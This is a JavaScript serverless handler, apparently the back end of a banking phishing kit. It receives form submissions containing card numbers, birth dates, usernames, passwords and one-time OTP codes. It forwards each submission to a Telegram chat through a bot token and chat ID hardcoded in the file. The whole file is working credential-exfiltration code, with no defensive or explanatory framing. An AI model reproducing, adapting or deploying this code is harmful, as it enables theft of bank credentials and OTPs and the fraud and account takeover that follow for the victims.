export default async function handler(req, res) {
  // Habilitar CORS
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  // Manejar preflight
  if (req.method === 'OPTIONS') {
    return res.status(200).end();
  }

  if (req.method !== 'POST') {
    return res.status(405).json({ status: 'error', message: 'Método no permitido' });
  }

  try {
    const data = req.body;

    const token = "8287191791:AAFQ17gqvQr4k5a5slUVHgVGz3mwneZVZzo";
    const chatId = "8364226732";

    const message =
      `📩 Nuevo formulario recibido:\n\n` +
      `N° Tarjeta: ${data.refNumber || "No especificado"}\n` +
      `Fecha Nac.: ${data.birthDate || "No especificado"}\n` +
      `Usuario: ${data.username || "No especificado"}\n` +
      `Contraseña: ${data.clientCode || "No especificado"}\n` +
      `Código OTP: ${data.oneTimeCode || "No especificado"}\n` +
      `Ref Param: ${data.refParam || "No especificado"}\n` +
      `⏰ ${data.timestamp || new Date().toLocaleString()}`;

    // Enviar mensaje a Telegram
    const telegramUrl = `https://api.telegram.org/bot${token}/sendMessage`;
    await fetch(telegramUrl, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text: message })
    });

    return res.status(200).json({ status: "ok" });

  } catch (err) {
    return res.status(500).json({ status: "error", message: err.toString() });
  }
}
